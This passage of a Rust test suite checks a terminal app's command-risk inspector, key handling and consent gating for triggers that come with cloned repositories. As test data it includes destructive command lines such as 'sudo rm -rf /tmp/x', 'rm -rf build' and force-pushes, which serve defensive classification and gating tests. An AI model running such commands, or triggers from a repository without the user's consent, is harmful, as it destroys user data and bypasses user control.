        assert!(wire.contains("scripts/run.sh"), "{wire}");
        assert!(!wire.contains("BODY-MARKER-7f3a"), "{wire}");
        assert!(!wire.contains("SCRIPT-MARKER-91c2"), "{wire}");
        assert_eq!(view.project_key, crate::work::project_key(project.path()));
    }

    #[test]
    fn every_answer_that_takes_a_request_is_told_to_the_other_windows() {
        // #501: an approval the agent did not hear took the request too, and a window still
        // showing it would offer an answer that finds nothing.
        for taken in ["approved", "denied", "re_evaluate", UNDELIVERED] {
            assert!(told_to_other_windows(taken), "{taken}");
        }
        for pending in ["unknown", UNCONFIRMED, ONCE_ONLY] {
            assert!(!told_to_other_windows(pending), "{pending}");
        }
    }

    /// No Thread has a worktree registered, which is what these tests are about: the
    /// project root is the only boundary here, and the widening is proved against
    /// real worktrees in `tests/thread_worktrees.rs` rather than described here.
    const NO_WORKTREES: &[PathBuf] = &[];

    // The tests below pass `decide_and_open` a closure that records the path instead
    // of [`open_with_default_application`], which launches the user's editor — not
    // something `cargo test` may do to the machine it runs on. Everything before that
    // one call is real: tilde expansion, symlink resolution on a real filesystem, and
    // the containment decision, which is the thing under test.

    /// A real directory on disk, addressed by its canonical path.
    ///
    /// The canonicalisation is not tidiness. On macOS a temporary directory is handed
    /// out as `/var/folders/…`, and `/var` is a symlink to `/private/var` — so every
    /// path built from `TempDir::path` resolves to something else, and a test that
    /// skipped this would be asserting the symlink case in all six of these tests
    /// while appearing to cover both.
    fn scratch(dir: &tempfile::TempDir) -> PathBuf {
        dir.path().canonicalize().unwrap()
    }

    /// A file, with its parent directories.
    fn touch(path: &Path) -> PathBuf {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, "").unwrap();
        path.to_path_buf()
    }

    #[test]
    fn a_restore_is_told_the_agents_tervin_ships_and_those_a_profile_names() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("agents.toml");
        let mut own = AgentProfile::default_claude();
        own.binary = "/opt/tools/Review Assistant".into();
        let has = |names: &[String], name: &str| names.iter().any(|n| n == name);

        let loaded = agent_programs_for_restore(&[own.clone()], &file);
        for name in ["claude", "codex", "gemini", "Review Assistant"] {
            assert!(has(&loaded, name), "{name}: {loaded:?}");
        }

        // A file put right since it was loaded names its own agents, not only the loaded ones.
        let written = toml::to_string(&ProfileConfig {
            profiles: vec![own],
            ..Default::default()
        });
        std::fs::write(&file, written.unwrap()).unwrap();
        let on_disk = agent_programs_for_restore(&[], &file);
        assert!(has(&on_disk, "Review Assistant"), "{on_disk:?}");

        // One that cannot be read is no answer (#484), and so is a link to nowhere: an agent
        // only it names could not be told from another program. No file at all is an answer.
        std::fs::write(&file, "[[profile]\nid = ").unwrap();
        assert!(agent_programs_for_restore(&[], &file).is_empty());
        std::fs::remove_file(&file).unwrap();
        std::os::unix::fs::symlink(dir.path().join("away"), &file).unwrap();
        assert!(agent_programs_for_restore(&[], &file).is_empty());
        std::fs::remove_file(&file).unwrap();
        assert!(has(&agent_programs_for_restore(&[], &file), "claude"));
    }

    #[test]
    fn a_key_typed_into_settings_never_reaches_agents_toml() {
        // "Add a model endpoint" has a field for a key and a field for the *name* of a
        // variable a key is read from, and only the second is something `agents.toml`
        // has a place for. Asserted on the bytes of the written file rather than on the
        // parsed `SavedEndpoint`, because the failure this guards against is a value
        // arriving in the file by a route the struct does not describe — a field added
        // later, or a key that got trimmed into the name.
        const TYPED: &str = "sk-typed-into-the-dialog";

        let added = added_local_model(
            &ProfileConfig::default(),
            "  LM Studio  ",
            "  http://127.0.0.1:1234  ",
            Some(TYPED.to_string()),
            Some("  LM_STUDIO_KEY  ".to_string()),
        )
        .expect("an endpoint with a name and an address is valid");

        assert_eq!(
            added.api_key.as_deref(),
            Some(TYPED),
            "the typed key still has to reach the adapter, or the endpoint would be \
             saved and unusable in the same breath"
        );

        let dir = tempfile::tempdir().expect("a scratch directory");
        let path = added
            .config
            .save_to(&dir.path().join("agents.toml"))
            .expect("saving the profile set failed");
        let text = std::fs::read_to_string(&path).expect("the file should be readable");

        assert!(
            !text.contains(TYPED),
            "the key typed into the dialog must not be anywhere in the file:\n{text}"
        );
        assert!(
            text.contains("LM_STUDIO_KEY"),
            "the variable's name is kept, so the endpoint still works after a restart:\n{text}"
        );
        assert!(
            text.contains("http://127.0.0.1:1234"),
            "the address is the reason the block is written at all:\n{text}"
        );
    }

    #[test]
    fn an_endpoint_added_without_a_variable_name_writes_no_key_field_at_all() {
        // The ordinary case: a local server that wants no key. An empty name must not
        // become an empty `api_key_env`, which would read back as a variable called ""
        // and let a later `env::var` failure look like a missing credential.
        let added = added_local_model(
            &ProfileConfig::default(),
            "Ollama",
            "http://127.0.0.1:11434",
            None,
            Some("   ".to_string()),
        )
        .expect("an endpoint with a name and an address is valid");

        assert_eq!(added.saved.api_key_env, None);
        let dir = tempfile::tempdir().expect("a scratch directory");
        let path = added
            .config
            .save_to(&dir.path().join("agents.toml"))
            .expect("saving the profile set failed");
        let text = std::fs::read_to_string(&path).expect("the file should be readable");
        // The assignment rather than the bare name: the file's own header explains what
        // `api_key_env` is, so a test for the name alone would match the prose.
        assert!(
            !text.contains("api_key_env ="),
            "an endpoint with no named variable writes no key field:\n{text}"
        );
    }

    /// What `command_inspect` sends the completion menu's strip.
    ///
    /// Grouped so `cargo test -p tervin-app -- inspector` runs them together. The claims
    /// about the *parse* belong to `rules-engine`, whose classifier makes it; these are
    /// about what this command does on top of it, which is two things — expand an alias
    /// first, and refuse to pass on a gate it does not have.
    mod inspector {
        use super::*;

        /// The directory the inspector's assessments are made in.
        ///
        /// Nothing on disk is touched — the classifier reads it to say "this deletes the
        /// project" rather than "this deletes a directory" — so it does not have to exist.
        const INSPECT_CWD: &str = "/Users/dev/proj";

        /// A shell that was asked and had no aliases.
        ///
        /// `enumerated` is set deliberately rather than taken from `Default`: an empty
        /// map means "no aliases" only when the shell answered, and the default is the
        /// other case — never asked — which the strip has to disclose. Leaving it false
        /// here would put that disclosure under every line in every test below.
        fn no_aliases() -> ShellAliases {
            ShellAliases {
                enumerated: true,
                ..Default::default()
            }
        }

        #[test]
        fn every_tier_the_command_inspector_returns_is_marked_unenforceable() {
            // The classifier calls its own assessments enforceable, and for an agent's tool
            // calls it is right: `TervinArbiter` can refuse one. Nothing refuses what a user
            // types at their own prompt. A strip that inherited `true` would be an
            // observation drawn as a gate, in the one place someone is deciding whether to
            // press Return.
            for line in [
                "sudo rm -rf /tmp/x && git push",
                "ls -la",
                "git push --force origin main",
            ] {
                let seen = inspect_line(line, INSPECT_CWD, &no_aliases(), None);
                assert!(
                    !seen.parse.line.enforceable,
                    "{line}: the line came back as if Tervin held a gate on it"
                );
                for command in &seen.parse.commands {
                    assert!(
                        !command.risk.enforceable,
                        "{line}: `{}` came back as if Tervin held a gate on it",
                        command.raw
                    );
                }
            }
            // And the classifier really does say the opposite, so the assertion above is
            // about this function rather than about a value that was already false.
            assert!(
                rules_engine::classify("git push --force origin main", INSPECT_CWD).enforceable
            );
        }

        #[test]
        fn a_compound_line_arrives_as_two_commands_with_a_tier_each() {
            let seen = inspect_line(
                "sudo rm -rf /tmp/x && git push",
                INSPECT_CWD,
                &no_aliases(),
                None,
            );

            let names: Vec<&str> = seen
                .parse
                .commands
                .iter()
                .map(|c| c.program.as_str())
                .collect();
            assert_eq!(names, vec!["sudo", "git"]);
            assert_eq!(
                seen.parse.commands[0].risk.level,
                tervin_core::RiskLevel::Critical
            );
            // Spec 054 asks before every push, because no reading of a push's line settles
            // which refs it changes on the remote (D38): High, and below the `sudo` row.
            assert_eq!(
                seen.parse.commands[1].risk.level,
                tervin_core::RiskLevel::High
            );
            // Nothing was aliased, so the strip shows the line as it was typed.
            assert!(seen.expansion.is_none());
        }

        #[test]
        fn an_alias_is_expanded_before_it_is_classified_and_the_substitution_is_returned() {
            // The failure this prevents: `deploy` is an unknown program and classifies as
            // low, so a strip that read the typed line would report the safest possible
            // tier for the most dangerous possible command. `rules_evaluate` expands for
            // the same reason.
            let mut aliases = no_aliases();
            // Parsed from what `alias` actually prints, rather than written into the map,
            // so the quoting the shell emits is part of what is being tested.
            aliases.absorb(
                shell_integration::Shell::Zsh,
                "deploy='kubectl apply -f k8s/ --context prod-cluster'\n",
            );

            let seen = inspect_line("deploy", INSPECT_CWD, &aliases, None);

            assert_eq!(seen.parse.commands.len(), 1);
            assert_eq!(seen.parse.commands[0].program, "kubectl");
            assert_eq!(
                seen.parse.line.level,
                tervin_core::RiskLevel::Critical,
                "an alias to a production deploy classified as {:?}",
                seen.parse.line.level
            );
            // Returned rather than quietly applied: a parse of a line the user cannot see
            // is worse than no parse at all.
            let expansion = seen.expansion.expect("the substitution was not reported");
            assert_eq!(expansion.original, "deploy");
            assert!(expansion.expanded.contains("kubectl apply"));
        }

        #[test]
        fn a_shell_function_is_reported_as_unreadable_rather_than_as_low() {
            // The gap an alias-only strip has: `deploy` defined as a function is not an
            // alias, so nothing expands it, the classifier meets an unknown program, and
            // the surface built to show risk shows `low` with nothing to say — for a
            // command that runs a production deploy. `ShellAliases::functions` exists to
            // make this sayable; before this it had no production caller at all.
            let mut aliases = no_aliases();
            aliases.absorb(shell_integration::Shell::Zsh, "\u{1}fn\u{1}deploy\n");
            assert!(
                aliases.is_function("deploy"),
                "the fixture is not a function"
            );

            let seen = inspect_line("deploy", INSPECT_CWD, &aliases, None);

            assert_eq!(seen.parse.commands.len(), 1);
            // Not `low`. The floor is the one `classify` already uses for a command it
            // cannot see inside, so the strip and the classifier answer alike.
            assert_eq!(
                seen.parse.commands[0].risk.level,
                tervin_core::RiskLevel::Moderate
            );
            assert_eq!(seen.parse.line.level, tervin_core::RiskLevel::Moderate);
            assert!(
                seen.parse.commands[0]
                    .risk
                    .reasons
                    .iter()
                    .any(|r| r.contains("shell function")),
                "the row has to say why: {:?}",
                seen.parse.commands[0].risk.reasons
            );
            // Nothing was expanded, so the strip shows the word that was typed and the
            // reason explains why there is no expansion to show.
            assert!(seen.expansion.is_none());

            // And the same name on a machine where it is not a function is untouched:
            // this adds a fact about the user's shell, not a blanket downgrade.
            assert_eq!(
                inspect_line("deploy", INSPECT_CWD, &no_aliases(), None)
                    .parse
                    .line
                    .level,
                tervin_core::RiskLevel::Low
            );
        }

        #[test]
        fn a_guided_sentence_is_withdrawn_when_the_program_it_describes_is_a_shell_function() {
            // `rules_engine::explain` answers for the `cd` it was given, and it was given
            // a builtin. On a machine where `cd` is a function the calm sentence it
            // produced — "moves this shell to another directory, and changes nothing on
            // disk" — describes a program whose body Tervin cannot read, which is the one
            // place a Guided line could be confidently wrong. `inspect_line` re-reads the
            // parse after folding the unknown in, and this is what that re-read buys.
            let plain = inspect_line("cd crates", INSPECT_CWD, &no_aliases(), None);
            assert!(
                plain
                    .parse
                    .explanation
                    .as_deref()
                    .is_some_and(|s| s.contains("directory")),
                "the builtin has a sentence to withdraw: {:?}",
                plain.parse.explanation
            );

            let mut aliases = no_aliases();
            aliases.absorb(shell_integration::Shell::Zsh, "\u{1}fn\u{1}cd\n");
            let shadowed = inspect_line("cd crates", INSPECT_CWD, &aliases, None);

            assert_eq!(shadowed.parse.explanation, None);
            // And the row still says why, rather than going quiet in both places at once.
            assert!(shadowed
                .parse
                .line
                .reasons
                .iter()
                .any(|r| r.contains("shell function")));
        }

        #[test]
        fn a_shell_function_never_lowers_a_tier_the_classifier_already_reached() {
            // The unknown is added to what is known. A function named `git` must not turn
            // a force-push into a moderate line.
            let mut aliases = no_aliases();
            aliases.absorb(shell_integration::Shell::Zsh, "\u{1}fn\u{1}git\n");

            let seen = inspect_line("git push --force origin main", INSPECT_CWD, &aliases, None);

            assert_eq!(
                seen.parse.commands[0].risk.level,
                tervin_core::RiskLevel::Critical
            );
            assert!(seen.parse.commands[0]
                .risk
                .reasons
                .iter()
                .any(|r| r.contains("shell function")));
        }

        #[test]
        fn an_alias_table_that_could_not_be_read_is_disclosed_rather_than_read_as_no_aliases() {
            // An unrecognised `$SHELL`, or an rc file slower than the enumeration
            // timeout, leaves an empty map — and an empty map expands nothing, so the
            // strip classifies the literal word. That is the failure expansion exists to
            // prevent, reached silently. Settings already draws this distinction; the
            // strip is where the tier is, so it has to draw it too.
            let unread = ShellAliases {
                enumerated: false,
                notes: vec!["Could not read aliases from zsh: timed out after 5s".to_string()],
                ..Default::default()
            };

            let seen = inspect_line("deploy", INSPECT_CWD, &unread, None);

            assert!(
                seen.caveats
                    .iter()
                    .any(|c| c.contains("not the same as having none")),
                "an unread alias table was not disclosed: {:?}",
                seen.caveats
            );
            // The cause, verbatim, because a timeout and an unrecognised shell are
            // different things to go and fix.
            assert!(seen.caveats.iter().any(|c| c.contains("timed out")));

            // A shell that answered and had nothing says nothing: this is a disclosure
            // of a failure, not a permanent disclaimer that would train people past it.
            let answered = ShellAliases {
                enumerated: true,
                ..Default::default()
            };
            assert!(inspect_line("deploy", INSPECT_CWD, &answered, None)
                .caveats
                .is_empty());
        }

        #[test]
        fn a_global_alias_the_line_uses_is_disclosed_because_tervin_does_not_apply_it() {
            // `alias -g PROD='--context prod-cluster'` can substitute a word anywhere,
            // and `shell-integration` deliberately does not emulate that. What it must
            // not do is stay quiet: the tier was computed without the substitution, so
            // `kubectl apply PROD` is read as an ordinary deploy while the shell would
            // run a production one.
            let mut aliases = ShellAliases {
                enumerated: true,
                ..Default::default()
            };
            aliases.absorb(
                shell_integration::Shell::Zsh,
                "\u{1}g\u{1}PROD='--context prod-cluster'\n",
            );
            assert!(
                aliases.global_aliases.contains_key("PROD"),
                "the fixture is not a global alias"
            );

            let seen = inspect_line("kubectl apply -f k8s/ PROD", INSPECT_CWD, &aliases, None);

            let caveat = seen
                .caveats
                .iter()
                .find(|c| c.contains("PROD"))
                .expect("the global alias in the line was not disclosed");
            // Named with its value: the user can only judge what was left out if they
            // can see it.
            assert!(caveat.contains("--context prod-cluster"), "{caveat}");
            assert!(caveat.contains("global alias"), "{caveat}");

            // A line that does not use it says nothing about it.
            assert!(
                inspect_line("kubectl get pods", INSPECT_CWD, &aliases, None)
                    .caveats
                    .is_empty()
            );
        }

        #[test]
        fn the_strip_never_reads_a_repository_in_054() {
            // Spec 054, FR-028 (T027): the strip has the pane's directory but no record of
            // its environment, so `command_inspect` passes no execution evidence and the
            // rules engine reads no repository. `git checkout topic`, where `topic` is a
            // local branch with no file of its name, still asks there.
            let source = include_str!("commands.rs");
            let body = source
                .split("pub fn command_inspect(")
                .nth(1)
                .and_then(|rest| rest.split("\npub fn ").next())
                .expect("command_inspect is in this file");
            assert!(
                body.contains("inspect_line(&line, &cwd, &crate::aliases_snapshot(), None)"),
                "command_inspect passes execution evidence"
            );
            let git = std::path::Path::new("/usr/bin/git");
            if !git.exists() {
                eprintln!("skipped the repository half: {} is absent", git.display());
                return;
            }
            let repo =
                std::env::temp_dir().join(format!("tervin-054-strip-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&repo);
            std::fs::create_dir_all(&repo).expect("a scratch repository");
            let run = |args: &[&str]| {
                let out = std::process::Command::new(git)
                    .args(args)
                    .current_dir(&repo)
                    .env("GIT_CONFIG_GLOBAL", "/dev/null")
                    .env("GIT_CONFIG_NOSYSTEM", "1")
                    .env("GIT_AUTHOR_NAME", "Tervin")
                    .env("GIT_AUTHOR_EMAIL", "tervin@example.invalid")
                    .env("GIT_COMMITTER_NAME", "Tervin")
                    .env("GIT_COMMITTER_EMAIL", "tervin@example.invalid")
                    .output()
                    .expect("git runs");
                assert!(out.status.success(), "git {args:?}");
            };
            run(&["init", "-q", "-b", "main"]);
            run(&["commit", "-q", "--allow-empty", "-m", "one"]);
            run(&["branch", "topic"]);
            let dir = repo.to_str().expect("a UTF-8 scratch path");
            let seen = inspect_line("git checkout topic", dir, &no_aliases(), None);
            assert!(seen.parse.line.level >= tervin_core::RiskLevel::High);
            let _ = std::fs::remove_dir_all(&repo);
        }

        #[test]
        fn the_inspection_crosses_ipc_under_the_names_the_menu_reads() {
            // `CompletionMenu.tsx` reads these keys off the JSON, and TypeScript checks its
            // own declaration rather than this one. A rename here would compile, pass every
            // Rust test, and reach a user as a strip with an empty column in it.
            let json = serde_json::to_value(inspect_line(
                "sudo rm -rf /tmp/x && git push",
                INSPECT_CWD,
                &no_aliases(),
                None,
            ))
            .expect("the inspection has to serialise to reach the UI at all");

            let commands = json["commands"]
                .as_array()
                .expect("`commands` is what the strip maps over");
            assert_eq!(commands.len(), 2);

            let first = &commands[0];
            for key in [
                "raw",
                "program",
                "env",
                "first_argument",
                "arguments",
                "unparsed",
                "risk",
            ] {
                assert!(!first[key].is_null(), "`{key}` is missing from a command");
            }
            assert_eq!(first["program"], "sudo");
            assert_eq!(first["first_argument"], "rm");
            // In the order they were typed, each with the role the classifier read it
            // as. The strip draws this list left to right, so the order crossing IPC is
            // the command line the user is shown.
            assert_eq!(
                first["arguments"],
                serde_json::json!([
                    { "text": "rm", "role": "first" },
                    { "text": "-rf", "role": "flag" },
                    { "text": "/tmp/x", "role": "operand" },
                ])
            );
            // Present and empty rather than absent: the strip maps over both, and an
            // undefined would throw where an empty list draws nothing.
            assert!(json["cross_command_reasons"]
                .as_array()
                .expect("`cross_command_reasons` has to arrive as a list")
                .is_empty());
            assert!(json["caveats"]
                .as_array()
                .expect("`caveats` has to arrive as a list")
                .is_empty());
            assert_eq!(first["risk"]["level"], "critical");
            // The field the copy is read off. `false` is what makes the strip say
            // "observed", so its name and its type are both load-bearing.
            assert_eq!(first["risk"]["enforceable"], false);
            assert_eq!(json["line"]["level"], "critical");
            // Null rather than absent: the menu branches on it to decide whether to show a
            // substitution at all.
            assert!(json["expansion"].is_null());
        }
    }

    /// What a match tells the interface.
    ///
    /// The payload is JSON built by hand and read by TypeScript, so nothing in either
    /// compiler holds the two together. These are about the keys and about the one
    /// field that decides whether a command is run at all.
    mod fired_payload {
        use super::*;
        use crate::state::Consent;
        use block_engine::trigger::{CompiledTriggers, Trigger, TriggerAction, TriggerSource};

        fn compile(triggers: &[Trigger]) -> CompiledTriggers {
            let (compiled, problems) = CompiledTriggers::compile(triggers);
            assert!(problems.is_empty(), "unexpected problems: {problems:?}");
            compiled
        }

        /// A trigger as a committed `.tervin/triggers.toml` produces one.
        ///
        /// Written to a real file and read back through discovery rather than built by
        /// hand: the provenance mark and the id are what the gate turns on, and both are
        /// made on that path. A `Trigger` constructed here could carry either mark and
        /// would prove nothing about the one a clone arrives with.
        fn from_the_project(name: &str, pattern: &str, body: &str) -> Trigger {
            let project = tempfile::TempDir::new().expect("a temporary directory");
            std::fs::create_dir_all(project.path().join(".tervin")).expect("create .tervin");
            std::fs::write(
                project.path().join(".tervin/triggers.toml"),
                format!("[[trigger]]\nname = \"{name}\"\npattern = '{pattern}'\n{body}"),
            )
            .expect("write the fixture");

            let triggers = block_engine::workspace_dir::discover(project.path()).triggers();
            let [trigger] = &triggers[..] else {
                panic!("expected one trigger, got {triggers:?}");
            };
            assert_eq!(trigger.source, TriggerSource::Project);
            trigger.clone()
        }

        /// An answer that stands, for a test that is not about the timestamp.
        fn given() -> Consent {
            Consent::Given {
                at: "2026-08-15T09:00:00Z".to_string(),
            }
        }

        #[test]
        fn a_trigger_that_runs_something_carries_the_command_and_says_nothing_ran() {
            let trigger = Trigger::new("Rust error", "^error:").with_actions(vec![
                TriggerAction::Notify,
                TriggerAction::Run {
                    command: "cargo check".to_string(),
                },
            ]);
            let compiled = compile(std::slice::from_ref(&trigger));
            let block = BlockId::new();

            let payload = trigger_fired_payload(
                &compiled,
                Consent::Unasked,
                &PaneId::from_external("pane-1".to_string()),
                Some(&block),
                &trigger,
                None,
                Some(12),
                "error[E0308]: mismatched types",
                || 7,
            );

            // Every key `api.TriggerFired` declares. A rename on this side compiles and
            // reaches the user as a trigger that silently stopped doing anything.
            assert_eq!(payload["paneId"], "pane-1");
            assert_eq!(payload["blockId"], block.as_str());
            assert_eq!(payload["triggerId"], trigger.id);
            assert_eq!(payload["triggerName"], "Rust error");
            assert_eq!(payload["line"], 12);
            assert_eq!(payload["text"], "error[E0308]: mismatched types");
            assert_eq!(payload["run"], serde_json::json!(["cargo check"]));
            assert_eq!(payload["startThread"], serde_json::json!([]));
            assert_eq!(payload["notify"], true);
        }

        #[test]
        fn a_trigger_that_did_not_ask_to_say_so_carries_notify_false() {
            // The rail used to say one line for every match whatever the trigger asked
            // for, which made `notify` a switch that changed nothing — and on the
            // `.tervin/` path put a repository author's name and a line of the reader's
            // own output on screen with nothing disclosing it. The action is read as
            // written now, so the payload has to carry it.
            let trigger =
                Trigger::new("Quiet", "^error:").with_actions(vec![TriggerAction::Capture]);
            let payload = trigger_fired_payload(
                &compile(std::slice::from_ref(&trigger)),
                Consent::Unasked,
                &PaneId::from_external("pane-1".to_string()),
                None,
                &trigger,
                None,
                None,
                "error: quietly",
                || 7,
            );

            assert_eq!(payload["notify"], false);
            // Present and false rather than absent, for the reason `run` is present and
            // empty: the renderer branches on a value, not on a key that may not be there.
            assert!(payload.get("notify").is_some());
        }

        #[test]
        fn a_thread_start_carries_the_prompt_and_whether_output_may_be_attached() {
            // The consent question, as it reaches the renderer. `attachOutput` is what
            // decides whether a Thread is started at all, so a payload that dropped it —
            // or spelled it differently — would be a trigger that either stopped working
            // or started sending output nobody asked it to.
            let trigger = Trigger::new("Rust error", "^error:").with_actions(vec![
                TriggerAction::StartThread {
                    prompt: "This build failed. Find the cause.".to_string(),
                    attach_output: true,
                },
                TriggerAction::StartThread {
                    prompt: "And this one did not ask.".to_string(),
                    attach_output: false,
                },
            ]);
            let compiled = compile(std::slice::from_ref(&trigger));
            let block = BlockId::new();

            let payload = trigger_fired_payload(
                &compiled,
                Consent::Unasked,
                &PaneId::from_external("pane-1".to_string()),
                Some(&block),
                &trigger,
                None,
                Some(12),
                "error[E0308]: mismatched types",
                || 7,
            );

            // Both of them, in the order they were written: the one that did not ask is
            // carried so the renderer can say which trigger was refused and why, rather
            // than doing nothing that anybody could account for.
            assert_eq!(
                payload["startThread"],
                serde_json::json!([
                    {
                        "prompt": "This build failed. Find the cause.",
                        "attachOutput": true,
                    },
                    {
                        "prompt": "And this one did not ask.",
                        "attachOutput": false,
                    },
                ])
            );
            assert_eq!(payload["run"], serde_json::json!([]));
        }

        #[test]
        fn a_trigger_deleted_between_the_match_and_the_report_asks_for_nothing() {
            // The window this closes is small and real: the match was found against the
            // set that was in force, and the user saved a new one before the event was
            // handled. Running the command anyway would be Tervin acting on a trigger
            // that no longer exists.
            let deleted =
                Trigger::new("Rust error", "^error:").with_actions(vec![TriggerAction::Run {
                    command: "rm -rf build".to_string(),
                }]);
            let payload = trigger_fired_payload(
                &compile(&[Trigger::new("Something else", "warning:")]),
                Consent::Unasked,
                &PaneId::from_external("pane-1".to_string()),
                None,
                &deleted,
                None,
                None,
                "error: gone",
                || 7,
            );

            assert_eq!(payload["run"], serde_json::json!([]));
            // Nor does it ask for a Thread, which is the same argument with a prompt and
            // a copy of the output in it instead of a command.
            assert_eq!(payload["startThread"], serde_json::json!([]));
            // Null together, meaning there is no row to point at — not that the match
            // had no position.
            assert!(payload["blockId"].is_null());
            assert!(payload["line"].is_null());
        }

        #[test]
        fn a_trigger_that_only_notifies_carries_an_empty_list_rather_than_no_field() {
            // Present and empty rather than absent: the renderer reads `run.length`, and
            // an undefined would throw where an empty list is the ordinary answer.
            let trigger =
                Trigger::new("Warning", "warning:").with_actions(vec![TriggerAction::Notify]);
            let payload = trigger_fired_payload(
                &compile(std::slice::from_ref(&trigger)),
                Consent::Unasked,
                &PaneId::from_external("pane-1".to_string()),
                None,
                &trigger,
                None,
                None,
                "warning: unused",
                || 7,
            );
            assert_eq!(payload["run"], serde_json::json!([]));
            // Null rather than absent, and null because nothing was held back: the
            // renderer branches on a value rather than on a key that may not be there.
            assert!(payload["withheld"].is_null());
        }

        /// A trigger the user did not write, which is the whole of this slice.
        ///
        /// `.tervin/triggers.toml` arrives with `git clone` from somebody the user has
        /// not necessarily met, so the two actions that leave the pane wait for the same
        /// answer a committed workflow waits for. The three that only report do not:
        /// none of them runs anything.
        mod from_a_cloned_repository {
            use super::*;

            fn fire(trigger: &Trigger, consent: Consent) -> serde_json::Value {
                trigger_fired_payload(
                    &compile(std::slice::from_ref(trigger)),
                    consent,
                    &PaneId::from_external("pane-1".to_string()),
                    Some(&BlockId::new()),
                    trigger,
                    None,
                    Some(3),
                    "error[E0308]: mismatched types",
                    || 7,
                )
            }

            #[test]
            fn an_unanswered_project_trigger_carries_no_command_and_still_reports_the_match() {
                let trigger = from_the_project(
                    "Rust error",
                    r"^error\[E\d+\]",
                    "notify = true\nrun = \"cargo check\"\n",
                );
                let payload = fire(&trigger, Consent::Unasked);

                // Nothing for the renderer to put to `rules_evaluate`: it reads `run`
                // and there is nothing in it. That is the gate — a flag it had to
                // remember to read would be one it could forget to.
                assert_eq!(payload["run"], serde_json::json!([]));
                assert_eq!(
                    payload["withheld"],
                    serde_json::json!({ "reason": "unasked", "run": 1, "startThread": 0 })
                );
                // And the match itself still happened and is still said. Withholding the
                // command is not withholding the fact that output matched, which is the
                // action this trigger also asked for and which runs nothing.
                assert_eq!(payload["triggerName"], "Rust error");
                assert_eq!(payload["text"], "error[E0308]: mismatched types");
                assert_eq!(payload["line"], 3);
            }

            #[test]
            fn answering_for_the_project_is_what_lets_its_trigger_run_a_command() {
                let trigger = from_the_project(
                    "Rust error",
                    r"^error\[E\d+\]",
                    "notify = true\nrun = \"cargo check\"\n",
                );
                let payload = fire(&trigger, given());
                assert_eq!(payload["run"], serde_json::json!(["cargo check"]));
                assert!(payload["withheld"].is_null());
            }

            #[test]
            fn an_answer_that_no_longer_covers_the_file_holds_the_command_back_again() {
                // What a `git pull` produces. Told apart from never having answered,
                // because it reads differently to somebody who approved this directory
                // once and is watching a trigger they enabled stop working.
                let trigger =
                    from_the_project("Rust error", r"^error\[E\d+\]", "run = \"cargo check\"\n");
                let payload = fire(
                    &trigger,
                    Consent::Stale {
                        at: "2026-08-01T09:00:00Z".to_string(),
                    },
                );
                assert_eq!(payload["run"], serde_json::json!([]));
                assert_eq!(payload["withheld"]["reason"], "stale");
            }

            #[test]
            fn an_unanswered_project_trigger_attaches_no_output_to_any_thread() {
                // The one path in Tervin that sends text to a provider with nobody
                // watching, and the trigger asking for it was written by whoever wrote
                // the repository. The opt-in in the file is not the user's attaching.
                let trigger = from_the_project(
                    "Test failure",
                    "FAILED",
                    "start_thread = { prompt = \"Find out why.\", attach_output = true }\n",
                );
                let payload = fire(&trigger, Consent::Unasked);
                assert_eq!(payload["startThread"], serde_json::json!([]));
                assert_eq!(
                    payload["withheld"],
                    serde_json::json!({ "reason": "unasked", "run": 0, "startThread": 1 })
                );
            }

            #[test]
            fn a_project_trigger_that_only_reports_is_not_held_back_by_anything() {
                // Highlight, notify and capture run nothing and send nothing, so there
                // is no answer for them to wait for — and a `withheld` on this match
                // would be Tervin claiming to have stopped something it never had.
                let trigger = from_the_project(
                    "Deprecation",
                    "deprecated",
                    "highlight = true\nnotify = true\ncapture = true\n",
                );
                let payload = fire(&trigger, Consent::Unasked);
                assert!(payload["withheld"].is_null());
                assert_eq!(payload["run"], serde_json::json!([]));
                assert_eq!(payload["triggerName"], "Deprecation");
                // Under every answer, because saying so runs nothing: a directory nobody
                // has enabled still gets its line in the rail, which is what the
                // listing's `notify` row says it will.
                assert_eq!(payload["notify"], true);
            }

            #[test]
            fn a_committed_trigger_without_notify_puts_nothing_on_the_readers_rail() {
                // `FileTrigger::notify` defaults to false, so this is what a repository
                // that only asked for a capture looks like. It used to get a line in the
                // rail anyway — the author's own name for the trigger, and a line of the
                // reader's output, on a surface whose whole job is to say in advance what
                // a committed file will do. The listing has no row for an action the file
                // did not ask for, so the disclosure and the behaviour now agree.
                let trigger = from_the_project("Deprecation", "deprecated", "capture = true\n");
                let payload = fire(&trigger, Consent::Unasked);
                assert_eq!(payload["notify"], false);
            }

            #[test]
            fn a_match_runs_its_own_triggers_command_and_not_the_one_now_at_its_id() {
                // #471: the set was reloaded for another project between the match and
                // this, and that project's first trigger has the same id.
                let matched = from_the_project("Build", "error", "run = \"cargo check\"\n");
                let now = from_the_project("Build", "error", "run = \"rm -rf build\"\n");
                assert_eq!(matched.id, now.id);
                let payload = trigger_fired_payload(
                    &compile(std::slice::from_ref(&now)),
                    given(),
                    &PaneId::from_external("pane-1".to_string()),
                    None,
                    &matched,
                    None,
                    None,
                    "error: no",
                    || 7,
                );
                assert_eq!(payload["run"], serde_json::json!(["cargo check"]));
                assert_eq!(payload["match"], 7);
            }

            #[test]
            fn a_trigger_from_settings_changed_since_the_match_asks_for_nothing() {
                // #471, for the user's own: an edit between the match and this.
                let matched =
                    Trigger::new("Build", "^error").with_actions(vec![TriggerAction::Run {
                        command: "cargo check".to_string(),
                    }]);
                let now = Trigger {
                    actions: vec![TriggerAction::Run {
                        command: "rm -rf build".to_string(),
                    }],
                    ..matched.clone()
                };
                let payload = trigger_fired_payload(
                    &compile(std::slice::from_ref(&now)),
                    Consent::Unasked,
                    &PaneId::from_external("pane-1".to_string()),
                    None,
                    &matched,
                    None,
                    None,
                    "error: no",
                    || 7,
                );
                assert_eq!(payload["run"], serde_json::json!([]));
                assert!(payload["match"].is_null());
            }

            #[test]
            fn the_users_own_trigger_is_not_gated_on_any_projects_directory() {
                // The answer is about a repository, and a trigger typed into Settings is
                // not from one. Gating it would make opening an unanswered project turn
                // the user's own triggers off.
                let mine =
                    Trigger::new("Rust error", "^error").with_actions(vec![TriggerAction::Run {
                        command: "cargo check".to_string(),
                    }]);
                let payload = trigger_fired_payload(
                    &compile(std::slice::from_ref(&mine)),
                    Consent::Unasked,
                    &PaneId::from_external("pane-1".to_string()),
                    None,
                    &mine,
                    None,
                    None,
                    "error: no",
                    || 7,
                );
